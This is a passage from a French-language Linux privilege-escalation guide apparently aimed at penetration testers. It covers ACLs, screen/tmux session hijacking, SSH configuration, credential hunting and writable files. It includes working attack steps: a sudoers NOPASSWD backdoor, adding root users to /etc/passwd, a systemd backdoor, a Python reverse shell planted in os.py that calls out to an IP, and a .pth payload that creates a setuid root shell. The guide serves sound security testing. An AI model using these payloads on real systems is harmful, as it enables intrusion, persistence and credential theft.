Les listes de contrôle d’accès (ACL) constituent la couche secondaire des permissions discrétionnaires et peuvent **remplacer les permissions traditionnelles ugo/rwx**. Ces permissions améliorent le contrôle de l’accès aux fichiers ou aux répertoires en permettant ou en refusant des droits à des utilisateurs précis qui ne sont ni propriétaires ni membres du groupe. Ce niveau de **granularité garantit une gestion des accès plus précise**. Vous trouverez plus de détails [**ici**](https://linuxconfig.org/how-to-manage-acls-on-linux).<sup>[[19]](#references)</sup>

**Accorder** à l’utilisateur « kali » les permissions de lecture et d’écriture sur un fichier :

```bash
setfacl -m u:kali:rw file.txt
#Set it in /etc/sudoers or /etc/sudoers.d/README (if the dir is included)

setfacl -b file.txt #Remove the ACL of the file
```

**Rechercher** dans le système les fichiers dotés d’ACL spécifiques :

```bash
getfacl -t -s -R -p /bin /etc /home /opt /root /sbin /usr /tmp 2>/dev/null
```

### <span class="translation-source-anchor" id="hidden-acl-backdoor-on-sudoers-drop-ins"></span>Porte dérobée ACL cachée dans les fichiers de configuration sudoers

Une erreur de configuration courante consiste à avoir un fichier appartenant à root dans `/etc/sudoers.d/`, avec le mode `440`, qui accorde malgré tout un accès en écriture à un utilisateur peu privilégié via une ACL.

```bash
ls -l /etc/sudoers.d/*
getfacl /etc/sudoers.d/<file>
```

Si vous voyez quelque chose comme `user:alice:rw-`, l’utilisateur peut ajouter une règle sudo malgré les bits de mode restrictifs :

```bash
echo 'alice ALL=(ALL) NOPASSWD:ALL' >> /etc/sudoers.d/<file>
visudo -cf /etc/sudoers.d/<file>
sudo -l
```

Il s’agit d’un vecteur de persistance et d’élévation de privilèges par ACL à fort impact, car il est facile de le manquer lors des vérifications limitées à `ls -l`.

## <span class="translation-source-anchor" id="open-shell-sessions"></span>Sessions shell ouvertes

L’accès à GNU Screen entre utilisateurs dépend de la **configuration et de l’ACL de la session en cours**, et pas seulement de sa version. [La documentation de GNU Screen indique](https://www.gnu.org/software/screen/manual/html_node/Multiuser-Session.html) que le programme doit être compilé avec la prise en charge multiutilisateur ; `multiuser on` et une autorisation `acladd` ou `aclchg` appropriée permettent à un autre utilisateur de s’attacher à la session. [Le manuel exige également setuid-root](https://www.gnu.org/software/screen/manual/html_node/Invoking-Screen.html) pour la recherche de sessions entre utilisateurs. La présence visible d’un socket appartenant à root ou d’un binaire `screen` SUID ne suffit pas, à elle seule, à établir qu’un shell root auquel on peut s’attacher est disponible. Avant de considérer cela comme une élévation de privilèges, vérifiez que la session active est en mode multiutilisateur, que l’utilisateur actuel dispose effectivement des permissions de saisie et d’exécution de commandes, et que le shell de cette session s’exécute avec les privilèges de son propriétaire.

### <span class="translation-source-anchor" id="screen-sessions-hijacking"></span>détournement de sessions screen

**Répertorier les sessions screen**

```bash
screen -ls
screen -ls <username>/ # Show another user' screen sessions

# Socket locations (some systems expose one as symlink of the other)
ls /run/screen/ /var/run/screen/ 2>/dev/null
```

![détournement de sessions screen - Emplacements des sockets (certains systèmes exposent l’un sous forme de lien symbolique de l’autre) : ls /run/screen/ /var/run/screen/ 2 /dev/null](<../../images/image (141).png>)

**Se rattacher à une session**

```bash
screen -dr <session> #The -d is to detach whoever is attached to it
screen -dr 3350.foo #In the example of the image
screen -x [user]/[session id]
```

## <span class="translation-source-anchor" id="tmux-sessions-hijacking"></span>détournement de sessions tmux

Ce problème concernait les **anciennes versions de tmux**. Je n’ai pas réussi à détourner une session tmux (v2.1) créée par root en tant qu’utilisateur non privilégié.

**Répertorier les sessions tmux**

```bash
tmux ls
ps aux | grep tmux #Search for tmux consoles not using default folder for sockets
tmux -S /tmp/dev_sess ls #List using that socket, you can start a tmux session in that socket with: tmux -S /tmp/dev_sess
```

![Emplacements des sockets (certains systèmes exposent l’un sous forme de lien symbolique de l’autre) - détournement de sessions tmux : tmux -S /tmp/dev sess ls Répertorier les sessions avec ce socket ; vous pouvez démarrer une session tmux sur ce socket…](<../../images/image (837).png>)

**Se rattacher à une session**

```bash
tmux attach -t myname #If you write something in this session it will appears in the other opened one
tmux attach -d -t myname #First detach the session from the other console and then access it yourself

ls -la /tmp/dev_sess #Check who can access it
rw-rw---- 1 root devs 0 Sep  1 06:27 /tmp/dev_sess #In this case root and devs can
# If you are root or devs you can access it
tmux -S /tmp/dev_sess attach -t 0 #Attach using a non-default tmux socket
```

Consultez la **machine Valentine de HTB** pour un exemple.

## SSH

### <span class="translation-source-anchor" id="debian-openssl-predictable-prng---cve-2008-0166"></span>Générateur pseudo-aléatoire prévisible d’OpenSSL sur Debian - CVE-2008-0166

Les clés générées avec les versions d’OpenSSL concernées sur Debian ou ses dérivés pendant la période historique de vulnérabilité peuvent présenter une aléa prévisible ; la distribution actuelle de l’hôte ou sa version corrigée d’OpenSSL ne permet pas de déterminer comment une ancienne clé a été générée. Vérifiez la **clé concernée** à l’aide d’une liste noire historique appropriée et examinez sa provenance. Le [manuel `ssh-vulnkey` de Debian](https://manpages.debian.org/wheezy/openssh-client/ssh-vulnkey.1.en.html) décrit la vérification des clés publiques et de `authorized_keys`, et [DSA-1571-1](https://security-tracker.debian.org/tracker/DSA-1571-1) consigne le correctif OpenSSL. Une entrée dans le fichier `authorized_keys` d’un compte privilégié ne constitue une piste d’élévation de privilèges que si la clé privée correspondante peut être récupérée et que la politique SSH effective accepte toujours cette clé pour ce compte ; une clé d’**hôte** faible ne constitue pas en soi un identifiant de connexion. Remplacez les clés compromises et supprimez leurs anciennes autorisations.

### <span class="translation-source-anchor" id="ssh-interesting-configuration-values"></span>Valeurs de configuration SSH intéressantes

- **PasswordAuthentication :** indique si l’authentification par mot de passe est autorisée. La valeur par défaut d’OpenSSH en amont est `yes` ; la configuration de la distribution peut la remplacer.
- **PubkeyAuthentication :** indique si l’authentification par clé publique est autorisée. La valeur par défaut est `yes`.
- **PermitEmptyPasswords** : lorsque l’authentification par mot de passe est autorisée, indique si le serveur autorise la connexion aux comptes dont le mot de passe est vide. La valeur par défaut est `no`.

### <span class="translation-source-anchor" id="login-control-files"></span>Fichiers de contrôle de connexion

Ces fichiers influent sur les personnes autorisées à se connecter et sur les modalités de connexion :

- **`/etc/nologin`** : s’il existe, il bloque les connexions des utilisateurs autres que root et affiche son message.
- **`/etc/securetty`** : limite les endroits où root peut se connecter (liste d’autorisation des TTY).
- **`/etc/motd`** : bannière affichée après la connexion (peut révéler des informations sur l’environnement ou la maintenance).

### <span class="translation-source-anchor" id="permitrootlogin"></span>Autoriser la connexion en tant que root

Indique si root peut se connecter via SSH. La valeur par défaut en amont d’OpenSSH est `prohibit-password` ; la configuration de la distribution peut la remplacer. Valeurs possibles :

- `yes` : root peut se connecter avec un mot de passe et une clé privée
- `without-password` ou `prohibit-password` : root ne peut se connecter qu’avec une clé privée
- `forced-commands-only` : root ne peut se connecter qu’avec une clé privée et si les options de commande sont spécifiées
- `no` : no

### <span class="translation-source-anchor" id="trusted-ssh-user-certificate-authorities"></span>Autorités de certification SSH de confiance pour les utilisateurs

`TrustedUserCAKeys` désigne les clés publiques auxquelles sshd fait confiance pour signer des certificats d’**utilisateur** . Si la clé privée de l’autorité de certification correspondante est lisible par un utilisateur disposant de moins de privilèges, vérifiez qui peut obtenir un certificat et pour quels principaux de compte celui-ci pourrait servir à s’authentifier. `AuthorizedPrincipalsFile` ou `AuthorizedPrincipalsCommand` peuvent limiter les noms acceptés ; si aucun des deux n’est configuré, le certificat doit contenir le nom du compte cible. `PermitRootLogin prohibit-password` bloque l’authentification de root par mot de passe, mais peut toujours autoriser l’authentification par certificat. La seule présence d’un chemin de clé exposé ne prouve pas qu’il donne accès : vérifiez la paire de clés publique/privée, les règles `Match` effectives, la politique du compte, la phrase secrète de la clé, sa révocation et les algorithmes de signature acceptés. N’incluez pas les octets d’une clé privée dans la sortie de l’énumération. Consultez le [manuel de configuration du serveur OpenSSH](https://man.openbsd.org/sshd_config#TrustedUserCAKeys).

Une clé privée d’autorité de certification peut aussi être utilisable **sans être lisible** par l’utilisateur actuel si une règle de délégation de privilèges permet à cet utilisateur d’exécuter une commande sans restriction de [signature de certificat, telle que `ssh-keygen -s`](https://man.openbsd.org/ssh-keygen#-s) sous l’identité du propriétaire de la clé. Faites le lien entre la commande et les arguments exacts autorisés, l’accès du compte signataire à la clé, l’autorité de certification publique approuvée par la configuration sshd effective, le principal accepté pour le compte cible, la période de validité du certificat et la politique de connexion de ce compte. Une commande de signature déléguée ou un fichier d’autorité de certification de confiance ne prouve pas à lui seul qu’un autre compte est accessible ; ne signez pas de certificat de test pendant l’énumération passive.

Pour le mécanisme distinct de confiance d’autorité de certification propre à chaque compte, consultez [Confusion des délimiteurs de principaux dans les certificats SSH](../../../network-services-pentesting/pentesting-ssh.md#ssh-certificate-principal-delimiter-confusion).

### <span class="translation-source-anchor" id="authorizedkeysfile"></span>Fichier des clés autorisées

Indique les fichiers contenant les clés publiques utilisables pour l’authentification des utilisateurs. Il peut contenir des jetons tels que `%h`, qui seront remplacés par le répertoire personnel. **Vous pouvez indiquer des chemins absolus** (commençant par `/`) ou des **chemins relatifs au répertoire personnel de l’utilisateur**. Par exemple :

```bash
AuthorizedKeysFile    .ssh/authorized_keys access
```

Cette configuration indique que si vous essayez de vous connecter avec la clé **privée** de l’utilisateur « **testusername** », SSH comparera la clé publique correspondante à celles qui se trouvent dans `/home/testusername/.ssh/authorized_keys` et `/home/testusername/access`.

### ForwardAgent/AllowAgentForwarding

Le transfert de l’agent SSH vous permet d’**utiliser vos clés SSH locales au lieu de laisser des clés** (sans phrase secrète!) sur votre serveur. Ainsi, vous pourrez **passer** par SSH **sur un hôte** , puis de là **passer sur un autre** hôte **à l’aide de** la **clé** qui se trouve sur votre **hôte initial**.

Vous devez définir cette option dans `$HOME/.ssh.config` comme suit :

```
Host example.com
  ForwardAgent yes
```

Notez que si `Host` vaut `*` chaque fois que l’utilisateur se connecte à une autre machine, cet hôte pourra accéder aux clés (ce qui pose un problème de sécurité).

Le fichier `/etc/ssh_config` peut **remplacer** ces **options** et autoriser ou refuser cette configuration.\
Le fichier `/etc/sshd_config` peut **autoriser** ou **refuser** le transfert de l’agent ssh avec le mot-clé `AllowAgentForwarding` (autorisé par défaut).

Si vous constatez que le transfert de l’agent est configuré dans un environnement, consultez la page suivante, car **vous pourriez en abuser pour élever vos privilèges** :


{{#ref}}
../../user-information/ssh-forward-agent-exploitation.md
{{#endref}}

## <span class="translation-source-anchor" id="interesting-files"></span>Fichiers intéressants

### <span class="translation-source-anchor" id="profiles-files"></span>Fichiers de profil

Le fichier `/etc/profile` et les fichiers dans `/etc/profile.d/` sont des **scripts exécutés lorsqu’un utilisateur ouvre un nouveau shell**. Par conséquent, si vous pouvez **écrire dans l’un d’eux ou le modifier, vous pouvez élever vos privilèges**.

```bash
ls -l /etc/profile /etc/profile.d/
```

Si vous trouvez un script de profil suspect, vérifiez s’il contient des **informations sensibles**.

### <span class="translation-source-anchor" id="passwdshadow-files"></span>Fichiers passwd/shadow

Selon le système d’exploitation, les fichiers `/etc/passwd` et `/etc/shadow` peuvent porter un autre nom ou avoir une copie de sauvegarde. Il est donc recommandé de **tous les trouver** et de **vérifier si vous pouvez les lire** afin de voir **s’ils contiennent des empreintes de mots de passe** :

```bash
#Passwd equivalent files
cat /etc/passwd /etc/pwd.db /etc/master.passwd /etc/group 2>/dev/null
#Shadow equivalent files
cat /etc/shadow /etc/shadow- /etc/shadow~ /etc/gshadow /etc/gshadow- /etc/master.passwd /etc/spwd.db /etc/security/opasswd 2>/dev/null
```

Il arrive que l’on trouve des **empreintes de mots de passe** dans le fichier `/etc/passwd` (ou son équivalent).

```bash
grep -v '^[^:]*:[x\*]' /etc/passwd /etc/pwd.db /etc/master.passwd /etc/group 2>/dev/null
```

### <span class="translation-source-anchor" id="writable-etcpasswd"></span>Fichier /etc/passwd accessible en écriture

Commencez par générer un mot de passe à l’aide de l’une des commandes suivantes.

```
openssl passwd -1 -salt hacker hacker
mkpasswd -m SHA-512 hacker
python2 -c 'import crypt; print crypt.crypt("hacker", "$6$salt")'
```

Ajoutez ensuite l’utilisateur `hacker` et le mot de passe généré.

```
hacker:GENERATED_PASSWORD_HERE:0:0:Hacker:/root:/bin/bash
```

Par exemple : `hacker:$1$hacker$TzyKlv0/R/c28R.GAeLw.1:0:0:Hacker:/root:/bin/bash`

Vous pouvez maintenant utiliser la commande `su` avec `hacker:hacker`.

Vous pouvez aussi utiliser les lignes suivantes pour ajouter un utilisateur fictif sans mot de passe.\
AVERTISSEMENT : vous risquez de réduire la sécurité actuelle de la machine.

```
echo 'dummy::0:0::/root:/bin/bash' >>/etc/passwd
su - dummy
```

REMARQUE : sur les plateformes BSD, `/etc/passwd` se trouve dans `/etc/pwd.db` et `/etc/master.passwd` ; de même, `/etc/shadow` est renommé `/etc/spwd.db`.

Vérifiez si vous pouvez **écrire dans certains fichiers sensibles**. Par exemple, pouvez-vous écrire dans un **fichier de configuration de service** ?

```bash
find / '(' -type f -or -type d ')' '(' '(' -user $USER ')' -or '(' -perm -o=w ')' ')' 2>/dev/null | grep -v '/proc/' | grep -v $HOME | sort | uniq #Find files owned by the user or writable by anybody
for g in `groups`; do find \( -type f -or -type d \) -group $g -perm -g=w 2>/dev/null | grep -v '/proc/' | grep -v $HOME; done #Find files writable by any group of the user
```

Par exemple, si la machine exécute un serveur **Tomcat** et que vous pouvez **modifier le fichier de configuration du service Tomcat dans /etc/systemd/** , vous pouvez alors modifier les lignes suivantes :

```
ExecStart=/path/to/backdoor
User=root
Group=root
```

Votre porte dérobée sera exécutée au prochain démarrage de Tomcat.

### <span class="translation-source-anchor" id="check-folders"></span>Vérifier les dossiers

Les dossiers suivants peuvent contenir des sauvegardes ou des informations intéressantes : **/tmp**, **/var/tmp**, **/var/backups, /var/mail, /var/spool/mail, /etc/exports, /root** (Vous ne pourrez probablement pas lire le dernier, mais essayez.)

```bash
ls -a /tmp /var/tmp /var/backups /var/mail/ /var/spool/mail/ /root
```

### <span class="translation-source-anchor" id="weird-locationowned-files"></span>Fichiers situés dans des emplacements inhabituels ou appartenant à des propriétaires particuliers

```bash
#root owned files in /home folders
find /home -user root 2>/dev/null
#Files owned by other users in folders owned by me
for d in `find /var /etc /home /root /tmp /usr /opt /boot /sys -type d -user $(whoami) 2>/dev/null`; do find $d ! -user `whoami` -exec ls -l {} \; 2>/dev/null; done
#Files owned by root, readable by me but not world readable
find / -type f -user root ! -perm -o=r 2>/dev/null
#Files owned by me or world writable
find / '(' -type f -or -type d ')' '(' '(' -user $USER ')' -or '(' -perm -o=w ')' ')' ! -path "/proc/*" ! -path "/sys/*" ! -path "$HOME/*" 2>/dev/null
#Writable files by each group I belong to
for g in `groups`;
      do printf "  Group $g:\n";
      find / '(' -type f -or -type d ')' -group $g -perm -g=w ! -path "/proc/*" ! -path "/sys/*" ! -path "$HOME/*" 2>/dev/null
      done
done
```

### <span class="translation-source-anchor" id="modified-files-in-last-mins"></span>Fichiers modifiés au cours des dernières minutes

```bash
find / -type f -mmin -5 ! -path "/proc/*" ! -path "/sys/*" ! -path "/run/*" ! -path "/dev/*" ! -path "/var/lib/*" 2>/dev/null
```

### <span class="translation-source-anchor" id="sqlite-db-files"></span>Fichiers de base de données SQLite

```bash
find / -name '*.db' -o -name '*.sqlite' -o -name '*.sqlite3' 2>/dev/null
```

Pour les bases de données applicatives lisibles, examinez les noms des tables et des colonnes à la recherche de noms d’utilisateur et de hachages de mots de passe. Trouver un hachage, retrouver le mot de passe correspondant et prouver sa réutilisation pour un compte local sont des étapes distinctes ; une chaîne hexadécimale générique de 32 caractères ne suffit pas à conclure qu’il s’agit de MD5 ni à établir l’accès à un compte.

### <span class="translation-source-anchor" id="_history-sudo_as_admin_successful-profile-bashrc-httpdconf-plan-htpasswd-git-credentials-rhosts-hostsequiv-dockerfile-docker-composeyml-files"></span>\*\_fichiers history, .sudo_as_admin_successful, profile, bashrc, httpd.conf, .plan, .htpasswd, .git-credentials, .rhosts, hosts.equiv, Dockerfile, docker-compose.yml

```bash
find / -type f \( -name "*_history" -o -name ".sudo_as_admin_successful" -o -name ".profile" -o -name "*bashrc" -o -name "httpd.conf" -o -name "*.plan" -o -name ".htpasswd" -o -name ".git-credentials" -o -name "*.rhosts" -o -name "hosts.equiv" -o -name "Dockerfile" -o -name "docker-compose.yml" \) 2>/dev/null
```

Si l’historique d’un shell lisible contient une commande `sudo` suivie d’une ligne courte ressemblant à un mot de passe, examinez manuellement les lignes environnantes. Un mot de passe saisi à l’invite normale de `sudo` n’est pas enregistré dans l’historique du shell ; une ligne suivante n’est qu’une éventuelle saisie accidentelle dans le shell, et non la preuve d’un mot de passe valide. Le marqueur `.sudo_as_admin_successful` indique une utilisation antérieure, et non une autorisation actuelle.

### <span class="translation-source-anchor" id="hidden-files"></span>Fichiers cachés

```bash
find / -type f -iname ".*" -ls 2>/dev/null
```

### <span class="translation-source-anchor" id="scriptbinaries-in-path"></span>**Scripts/binaires dans le PATH**

```bash
for d in `echo $PATH | tr ":" "\n"`; do find $d -name "*.sh" 2>/dev/null; done
for d in `echo $PATH | tr ":" "\n"`; do find $d -type f -executable 2>/dev/null; done
```

### <span class="translation-source-anchor" id="web-files"></span>**Fichiers Web**

```bash
ls -alhR /var/www/ 2>/dev/null
ls -alhR /srv/www/htdocs/ 2>/dev/null
ls -alhR /usr/local/www/apache22/data/
ls -alhR /opt/lampp/htdocs/ 2>/dev/null
```

### <span class="translation-source-anchor" id="backups"></span>**Sauvegardes**

Examinez les fichiers lisibles dans les répertoires de sauvegarde, ainsi que ceux dont le **nom** contient `backup` : une archive au nom opaque ou dotée d’une extension de chiffrement peut tout de même exposer d’anciennes données applicatives. Une archive chiffrée n’est qu’une exposition potentielle. La récupération du mot de passe, l’examen de son contenu, la récupération d’un hachage applicatif et la réutilisation de ce mot de passe pour un compte Unix sont des étapes distinctes à vérifier ; la présence d’un hachage dans une archive ne prouve pas qu’il est possible de se connecter à un compte local.

Les sauvegardes lisibles de machines virtuelles méritent le même examen. Une configuration VirtualBox `.vbox` peut identifier les images `.vdi` qui lui sont associées et contenir les métadonnées des clés de disque chiffrées ; [VirtualBox indique que la clé de données chiffrée est stockée dans la configuration de la machine virtuelle](https://docs.oracle.com/en/virtualization/virtualbox/7.0/user/AdvancedTopics.html). La configuration et l’image doivent toutes deux être accessibles pour pouvoir examiner le disque hors ligne. Un volume invité peut avoir sa propre [couche de chiffrement LUKS](https://gitlab.com/cryptsetup/cryptsetup/-/blob/main/man/cryptsetup.8.adoc), nécessitant une clé distincte. Même après un déchiffrement autorisé, d’anciens scripts ou fichiers de configuration peuvent contenir un mot de passe ; vérifiez que l’identifiant est toujours valable pour un compte de l’hôte et que la politique `sudo` effective de ce compte autorise une commande privilégiée avant de qualifier cela d’escalade locale. Répertoriez les chemins et les permissions sans copier, déchiffrer ni monter les images pendant l’énumération passive.

Lors de l’examen d’une archive lisible, listez les noms des éléments qu’elle contient avant d’en extraire quoi que ce soit : elle peut renfermer des fichiers d’authentification cachés, des éléments liés aux codes de récupération ou des clés SSH, même si les copies actives sont protégées. Les noms de fichiers ne fournissent qu’une piste ; vérifiez séparément les éléments et toute réutilisation de compte.

Donnez la priorité aux **archives lisibles appartenant à un autre utilisateur** dans les répertoires de sauvegarde, en particulier celles appartenant à root et celles accessibles grâce à l’appartenance à un groupe. Une ancienne archive peut contenir un secret de configuration ou d’authentification même si la copie active est protégée. Pour une interface Web locale de sauvegarde comme [Backrest](https://garethgeorge.github.io/backrest/), vérifiez le compte effectif du service et si un utilisateur disposant de privilèges moindres peut lire sa configuration ou s’authentifier auprès de l’interface. Ses [hooks](https://garethgeorge.github.io/backrest/docs/hooks) et son [interface de commande restic](https://github.com/garethgeorge/backrest/blob/main/proto/v1/service.proto) peuvent opérer avec les privilèges du démon en matière de fichiers et de commandes ; un écouteur limité à l’interface de bouclage ne suffit pas à déterminer l’impact. Le `passwordBcrypt` de Backrest est un hachage bcrypt encodé en base64 dans son [code d’authentification](https://github.com/garethgeorge/backrest/blob/main/internal/auth/auth.go), et non un mot de passe en clair. Confirmez l’identité du service, la validité des identifiants et l’accès au plan ou au dépôt concerné avant de considérer une archive exposée ou une interface utilisateur comme une limite de privilèges.

```bash
find /var /etc /bin /sbin /home /usr/local/bin /usr/local/sbin /usr/bin /usr/games /usr/sbin /root /tmp -type f \( -name "*backup*" -o -name "*\.bak" -o -name "*\.bck" -o -name "*\.bk" \) 2>/dev/null
```

### <span class="translation-source-anchor" id="known-files-containing-passwords"></span>Fichiers connus contenant des mots de passe

Lisez le code de [**linPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/linPEAS) : il recherche **plusieurs fichiers susceptibles de contenir des mots de passe**.\
**Un autre outil intéressant** que vous pouvez utiliser à cette fin est [**LaZagne**](https://github.com/AlessandroZ/LaZagne), une application open source permettant de récupérer de nombreux mots de passe stockés sur un ordinateur local sous Windows, Linux et Mac.

Si `/etc/guacamole/guacamole.properties` est accessible en lecture, examinez ses paramètres de connexion à la base de données `mysql-*`, `postgresql-*` ou `sqlserver-*`. Lorsque le compte est autorisé à lire les tables JDBC de Guacamole, `guacamole_connection_parameter` peut contenir des valeurs enregistrées de `username`, `password`, `private-key` ou `passphrase` SSH. Commencez par les ID de connexion et les noms des paramètres, puis examinez uniquement les lignes pertinentes ; une valeur enregistrée peut être un jeton dynamique ou une référence à un coffre-fort, plutôt qu’un secret réutilisable. Consultez le [schéma JDBC de Guacamole](https://guacamole.apache.org/doc/gug/jdbc-auth-schema.html) et les [paramètres de connexion SSH](https://guacamole.apache.org/doc/gug/configuring-guacamole.html).

Le [gestionnaire de mots de passe pswm](https://github.com/Julynx/pswm#usage) stocke par défaut un coffre-fort chiffré dans `~/.local/share/pswm/pswm`. Si le coffre-fort d’un autre utilisateur est visible, vérifiez à qui il appartient et si votre compte peut réellement le lire. Le chemin d’accès au coffre-fort ne révèle pas à lui seul les identifiants ; récupérer son mot de passe principal, trouver un mot de passe de compte réutilisable et confirmer les privilèges de ce compte sont des étapes distinctes.

La [base de données par défaut de Passpie](https://passpie.readthedocs.io/en/latest/faq.html#what-is-a-passpie-database) se trouve dans `~/.passpie/` ; elle comprend un trousseau de clés `.keys` et des fichiers d’identifiants chiffrés `.pass` dans des répertoires de groupes. Un répertoire de base de données visible n’est qu’une piste de chemin d’accès : confirmez l’accès à la clé et à l’entrée chiffrée pertinente, vérifiez si une phrase secrète principale est requise et déterminez si l’identifiant récupéré appartient à un compte plus privilégié. Passpie prend également en charge les [chemins de base de données personnalisés](https://passpie.readthedocs.io/en/latest/getting_started.html#multiple-databases) ; le chemin par défaut n’est donc pas exhaustif. L’énumération automatisée doit répertorier les métadonnées sans exporter d’identifiants ni afficher de matériel cryptographique.

### <span class="translation-source-anchor" id="logs"></span>Journaux

Si vous pouvez lire les journaux, vous pourrez peut-être y trouver des **informations intéressantes ou confidentielles**. Plus le journal est étrange, plus il sera intéressant (probablement).\
De plus, certaines **mauvaises** configurations (ou configurations compromises ?) des **journaux d’audit** peuvent vous permettre d’**enregistrer des mots de passe** dans les journaux d’audit, comme l’explique cet article : [https://www.redsiege.com/blog/2019/05/logging-passwords-on-linux/](https://www.redsiege.com/blog/2019/05/logging-passwords-on-linux/).<sup>[[36]](#references)</sup>

```bash
aureport --tty | grep -E "su |sudo " | sed -E "s,su|sudo,${C}[1;31m&${C}[0m,g"
grep -RE 'comm="su"|comm="sudo"' /var/log* 2>/dev/null
```

Pour **lire les journaux, le groupe** [**adm**](../../user-information/interesting-groups-linux-pe/index.html#adm-group) sera très utile.

### <span class="translation-source-anchor" id="shell-files"></span>Fichiers shell

```bash
~/.bash_profile # if it exists, read it once when you log in to the shell
~/.bash_login # if it exists, read it once if .bash_profile doesn't exist
~/.profile # if it exists, read once if the two above don't exist
/etc/profile # only read if none of the above exists
~/.bashrc # if it exists, read it every time you start a new shell
~/.bash_logout # if it exists, read when the login shell exits
~/.zlogin #zsh shell
~/.zshrc #zsh shell
```

### <span class="translation-source-anchor" id="generic-creds-searchregex"></span>Recherche de termes génériques / expressions régulières pour les identifiants

Vous devriez également rechercher les fichiers contenant le mot « **mot de passe** » dans leur **nom** ou dans leur **contenu**, ainsi que les adresses IP et les courriels dans les journaux, ou les expressions régulières de hachages.\
Je ne vais pas expliquer ici comment faire tout cela, mais si cela vous intéresse, vous pouvez consulter les dernières vérifications effectuées par [**linpeas**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/blob/master/linPEAS/linpeas.sh).

## <span class="translation-source-anchor" id="writable-files"></span>Fichiers accessibles en écriture

### <span class="translation-source-anchor" id="python-library-hijacking"></span>Détournement de bibliothèque Python

Si vous savez **où** un script Python sera exécuté et que vous **pouvez écrire dans** ce dossier ou **modifier les bibliothèques Python**, vous pouvez modifier la bibliothèque du système d’exploitation et y ajouter une porte dérobée (si vous pouvez écrire à l’emplacement où le script Python sera exécuté, copiez-collez la bibliothèque os.py).

Pour **ajouter une porte dérobée à la bibliothèque** , ajoutez simplement la ligne suivante à la fin de la bibliothèque os.py (modifiez l’IP et le PORT) :

```python
import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.10.14.14",5678));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);
```

#### <span class="translation-source-anchor" id="writable-pth-processed-by-siteaddsitedir"></span>Fichier `.pth` accessible en écriture, traité par `site.addsitedir()`

Ne considérez pas `site.addsitedir(DIR)` comme équivalent à `sys.path.append(DIR)`. Cette fonction traite également chaque fichier `*.pth` dans `DIR`. Une ligne commençant par `import` suivi d’une espace ou d’une tabulation est exécutée comme du code Python. Les lignes de chemin sont plutôt résolues par rapport au répertoire du site et ajoutées uniquement si elles existent.<sup>[[38]](#references)</sup>

Cela devient une élévation de privilèges lorsqu’un programme Python autorisé par sudo ou autrement privilégié appelle `site.addsitedir()` sur un répertoire accessible en écriture par l’utilisateur actuel ou par l’un de ses groupes. Le code `.pth` s’exécute pendant que le programme privilégié configure son chemin d’importation, avant l’exécution de son action normale.<sup>[[38]](#references)[[39]](#references)</sup>

```bash
# Find explicit consumers and inspect every selected directory's ownership
grep -R "site\.addsitedir" /opt /usr/local 2>/dev/null
namei -l /opt/app/plugins/dev
find /opt/app/plugins/dev -maxdepth 1 -type f -name '*.pth' -ls

# Verify execution through a one-line path configuration file
printf '%s\n' "import os; os.system('id')" > /opt/app/plugins/dev/probe.pth
sudo /usr/bin/python3 /opt/app/controller.py status
```

Le contenu exécutable d’un fichier `.pth` doit tenir sur une seule ligne, mais les points-virgules permettent d’enchaîner plusieurs instructions. Par exemple, un chemin d’exécution avec les privilèges root peut créer une copie de Bash avec le bit setuid ; invoquez Bash avec `-p` pour qu’elle conserve son identifiant effectif.<sup>[[39]](#references)</sup>

```bash
printf '%s\n' "import os; os.system('cp /bin/bash /tmp/rootshell; chmod 4755 /tmp/rootshell')" \
  > /opt/app/plugins/dev/pwn.pth
sudo /usr/bin/python3 /opt/app/controller.py status
/tmp/rootshell -p
```

L’option `-S` désactive uniquement l’initialisation automatique de `site` par Python. Elle ne protège pas un programme qui importe explicitement `site` et appelle `site.addsitedir()`. Supprimez les répertoires accessibles en écriture par un attaquant des chemins d’importation privilégiés et exigez que le répertoire et ses fichiers `.pth` appartiennent à l’administrateur privilégié et ne soient accessibles en écriture que par lui.<sup>[[38]](#references)[[39]](#references)</sup>

### <span class="translation-source-anchor" id="logrotate-exploitation"></span>Exploitation de logrotate

Une tâche `logrotate` privilégiée peut créer une possibilité d’écriture dans un fichier appartenant à un autre utilisateur lorsqu’elle effectue réellement la rotation d’un journal situé sous un répertoire qu’un utilisateur moins privilégié peut remplacer ou rediriger pendant la rotation. Un journal accessible en écriture ne constitue qu’un indice. Vérifiez la règle active exacte et ses directives `create`, `olddir` et `su` ; l’identité effective du planificateur ; les droits d’écriture et de recherche sur le répertoire parent du journal ; ainsi que la prise en charge du changement de destination par la version installée et sa configuration. Un shell privilégié ultérieur doit également charger le fichier obtenu pour qu’une écriture dans un fichier de démarrage entraîne l’exécution de commandes. Examinez la planification, la règle, la version et le conditionnement, ainsi que les métadonnées du chemin, sans déclencher de rotation ni tenter de provoquer la course.

> [!TIP]
> Ne considérez pas `3.18.0`, ni aucune chaîne de version à elle seule, comme un seuil déterminant l’exploitabilité. Le [journal des modifications en amont](https://github.com/logrotate/logrotate/blob/main/ChangeLog.md) consigne le renforcement de la gestion des répertoires et des liens symboliques dans plusieurs versions, et les distributions peuvent rétroporter des correctifs. Le [manuel en amont](https://github.com/logrotate/logrotate/blob/main/logrotate.8.in) recommande `su` lorsque root fait tourner des journaux dans des répertoires contrôlés par des utilisateurs non privilégiés ; vérifiez la règle effective et le comportement réel.

Vous trouverez des informations plus détaillées sur la vulnérabilité sur cette page : [https://tech.feedyourhead.at/content/details-of-a-logrotate-race-condition](https://tech.feedyourhead.at/content/details-of-a-logrotate-race-condition).<sup>[[37]](#references)</sup>

Vous pouvez exploiter cette vulnérabilité avec [**logrotten**](https://github.com/whotwagner/logrotten).

Cette vulnérabilité est très similaire à [**CVE-2016-1247**](https://www.cvedetails.com/cve/CVE-2016-1247/) **(journaux nginx),** donc chaque fois que vous découvrez que vous pouvez modifier des journaux, vérifiez qui les gère et si vous pouvez élever vos privilèges en remplaçant ces journaux par des liens symboliques.

### <span class="translation-source-anchor" id="etcsysconfignetwork-scripts-centosredhat"></span>/etc/sysconfig/network-scripts/ (CentOS/Red Hat)

